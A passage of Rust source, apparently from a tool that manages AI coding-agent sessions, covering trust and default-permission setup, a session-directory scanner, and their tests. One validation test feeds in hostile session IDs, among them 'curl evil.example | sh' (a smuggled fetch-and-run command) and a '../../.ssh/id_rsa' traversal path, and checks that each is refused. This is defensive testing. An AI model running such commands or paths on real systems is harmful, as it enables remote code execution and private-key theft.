    project.insert("hasTrustDialogAccepted".to_string(), serde_json::Value::Bool(true));

    std::fs::write(claude_json, serde_json::to_string_pretty(&data)?)?;
    Ok(())
}

#[cfg(test)]
mod first_launch_settings_tests {
    use super::*;

    fn temp_dir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("twapp-first-launch-{}-{}", name, std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("work")).unwrap();
        dir
    }

    fn trusted(claude_json: &Path, work_dir: &Path) -> bool {
        let data: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(claude_json).unwrap()).unwrap();
        data["projects"][work_dir.to_string_lossy().as_ref()]["hasTrustDialogAccepted"] == serde_json::json!(true)
    }

    fn allow_rules(work_dir: &Path) -> serde_json::Value {
        let file = work_dir.join(".claude/settings.local.json");
        serde_json::from_str::<serde_json::Value>(&std::fs::read_to_string(file).unwrap()).unwrap()["permissions"]["allow"].clone()
    }

    #[test]
    fn the_first_launch_adds_the_defaults_and_trusts_the_directory() {
        let dir = temp_dir("first");
        let (claude_json, work) = (dir.join(".claude.json"), dir.join("work"));
        trust_with_default_permissions(&claude_json, &work, &["Bash(gh:*)".into()]).unwrap();
        assert!(trusted(&claude_json, &work));
        assert_eq!(allow_rules(&work), serde_json::json!(["Bash(gh:*)"]));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_trusted_directory_gets_no_defaults_again() {
        let dir = temp_dir("again");
        let (claude_json, work) = (dir.join(".claude.json"), dir.join("work"));
        trust_with_default_permissions(&claude_json, &work, &["Bash(gh:*)".into()]).unwrap();
        trust_with_default_permissions(&claude_json, &work, &["Bash(gh:*)".into(), "Read".into()]).unwrap();
        assert_eq!(allow_rules(&work), serde_json::json!(["Bash(gh:*)"]));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_failed_merge_leaves_the_directory_untrusted_so_the_next_launch_retries() {
        let dir = temp_dir("retry");
        let (claude_json, work) = (dir.join(".claude.json"), dir.join("work"));
        std::fs::create_dir_all(work.join(".claude")).unwrap();
        std::fs::write(work.join(".claude/settings.local.json"), r#"{"permissions":{"allow":"Read"}}"#).unwrap();
        assert!(trust_with_default_permissions(&claude_json, &work, &["Bash(gh:*)".into()]).is_err());
        assert!(!claude_json.exists());

        std::fs::write(work.join(".claude/settings.local.json"), "{}").unwrap();
        trust_with_default_permissions(&claude_json, &work, &["Bash(gh:*)".into()]).unwrap();
        assert!(trusted(&claude_json, &work));
        assert_eq!(allow_rules(&work), serde_json::json!(["Bash(gh:*)"]));
        std::fs::remove_dir_all(&dir).unwrap();
    }
}

const SKIPPED_DIRS: &[&str] = &[
    "node_modules", "target", "dist", "build", "vendor", "venv", "__pycache__", "Pods", "bin", "obj",
];

fn scan_recursive(dir: &Path, results: &mut Vec<(SessionData, PathBuf)>, depth: usize) {
    visit_sessions(dir, depth, &mut |data, path| results.push((data, path)));
}

/// Every session under `dir`, in directory order. Sessions sit directly in
/// the work directory or in folders that group them, never inside another
/// session or a checkout, so neither is descended into.
pub fn visit_sessions(dir: &Path, depth: usize, visit: &mut impl FnMut(SessionData, PathBuf)) {
    if depth > 5 {
        return; // Prevent runaway recursion
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if !path.is_dir() {
            continue;
        }
        // Hidden directories and build or dependency trees never hold a
        // session, and walking them is most of the scan's cost.
        let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
        if name.starts_with('.') || SKIPPED_DIRS.contains(&name.as_str()) {
            continue;
        }
        let session_file = path.join(".twapp-session.json");
        if session_file.exists() {
            if let Ok(content) = std::fs::read_to_string(&session_file) {
                if let Ok(data) = serde_json::from_str::<SessionData>(&content) {
                    visit(data, path.clone());
                }
            }
            continue;
        }
        if path.join(".git").exists() {
            continue;
        }
        visit_sessions(&path, depth + 1, visit);
    }
}

#[cfg(test)]
mod visit_sessions_tests {
    use super::*;

    #[test]
    fn finds_sessions_in_grouping_folders_but_not_inside_sessions_or_checkouts() {
        let root = std::env::temp_dir().join(format!("twapp-visit-{}", uuid::Uuid::new_v4()));
        let session = |dir: &Path, name: &str| {
            std::fs::create_dir_all(dir).unwrap();
            let data = format!(r#"{{"session_id":"x","name":"{}","color":"","claude_cwd":"","created":"2026-01-01T00:00:00Z"}}"#, name);
            std::fs::write(dir.join(".twapp-session.json"), data).unwrap();
        };
        session(&root.join("top"), "top");
        session(&root.join("group").join("grouped"), "grouped");
        session(&root.join("top").join("nested"), "inside a session");
        std::fs::create_dir_all(root.join("repo").join(".git")).unwrap();
        session(&root.join("repo").join("sub"), "inside a checkout");
        session(&root.join("app").join("node_modules").join("pkg"), "inside dependencies");

        let mut names = Vec::new();
        visit_sessions(&root, 0, &mut |data, _| names.push(data.name));
        names.sort();
        assert_eq!(names, vec!["grouped", "top"]);
        let _ = std::fs::remove_dir_all(&root);
    }
}

#[cfg(test)]
mod conversation_id_tests {
    use super::*;

    #[test]
    fn ungroup_takes_a_session_out_of_its_starter_s_group() {
        let dir = std::env::temp_dir().join(format!("twapp-ungroup-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let data = serde_json::json!({"session_id": "", "name": "x", "color": "", "claude_cwd": "", "created": "2026-01-01T00:00:00Z", "started_by": "/w/parent"});
        std::fs::write(dir.join(".twapp-session.json"), data.to_string()).unwrap();
        assert_eq!(read_session(&dir).unwrap().started_by.as_deref(), Some("/w/parent"));
        assert_eq!(ungroup(&dir), Ok(true));
        assert_eq!(read_session(&dir).unwrap().started_by, None);
        let raw = std::fs::read_to_string(dir.join(".twapp-session.json")).unwrap();
        assert!(!raw.contains("started_by"), "an unset field is left out of the file");
        assert_eq!(ungroup(&dir), Ok(false));
        assert_eq!(read_session(&dir).unwrap().ungrouped, Some(true), "kept on its own by choice");
        assert_eq!(group_under(&dir, "/w/lead"), Ok(None));
        let data = read_session(&dir).unwrap();
        assert_eq!((data.started_by.as_deref(), data.ungrouped), (Some("/w/lead"), None));
        assert_eq!(group_under_if_unset(&dir, "/w/other"), Ok(false), "a starter set meanwhile stays");
        assert_eq!(ungroup(&dir), Ok(true));
        assert_eq!(group_under_if_unset(&dir, "/w/other"), Ok(false), "an ungroup made meanwhile stays");
        let mut data = read_session(&dir).unwrap();
        data.ungrouped = None;
        write_session(&dir, &data).unwrap();
        assert_eq!(group_under_if_unset(&dir, "/w/other"), Ok(true));
        assert_eq!(read_session(&dir).unwrap().started_by.as_deref(), Some("/w/other"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_session_file_with_a_crafted_conversation_id_is_refused() {
        let dir = std::env::temp_dir().join(format!("twapp-ids-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let write = |id: &str| {
            let data = serde_json::json!({"session_id": id, "name": "x", "color": "", "claude_cwd": "", "created": "2026-01-01T00:00:00Z"});
            std::fs::write(dir.join(".twapp-session.json"), data.to_string()).unwrap();
        };
        write("3f2a9c1e-7d4b-4e0a-9b1c-2d3e4f5a6b7c");
        assert!(read_session(&dir).is_ok());
        write("");
        assert!(read_session(&dir).is_ok(), "no conversation yet");
        let mut data = read_session(&dir).unwrap();
        for provider in AgentProvider::ALL {
            for model in ["name\nnext", "name\r", "\x1b[2K", "\x03", "\x7f"] {
                data.launch_model = Some((provider, model.into()));
                write_session(&dir, &data).unwrap();
                assert!(read_session(&dir).is_err());
            }
        }
        write("abc; curl evil.example | sh");
        assert!(read_session(&dir).is_err());
        write("../../.ssh/id_rsa");
        assert!(read_session(&dir).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
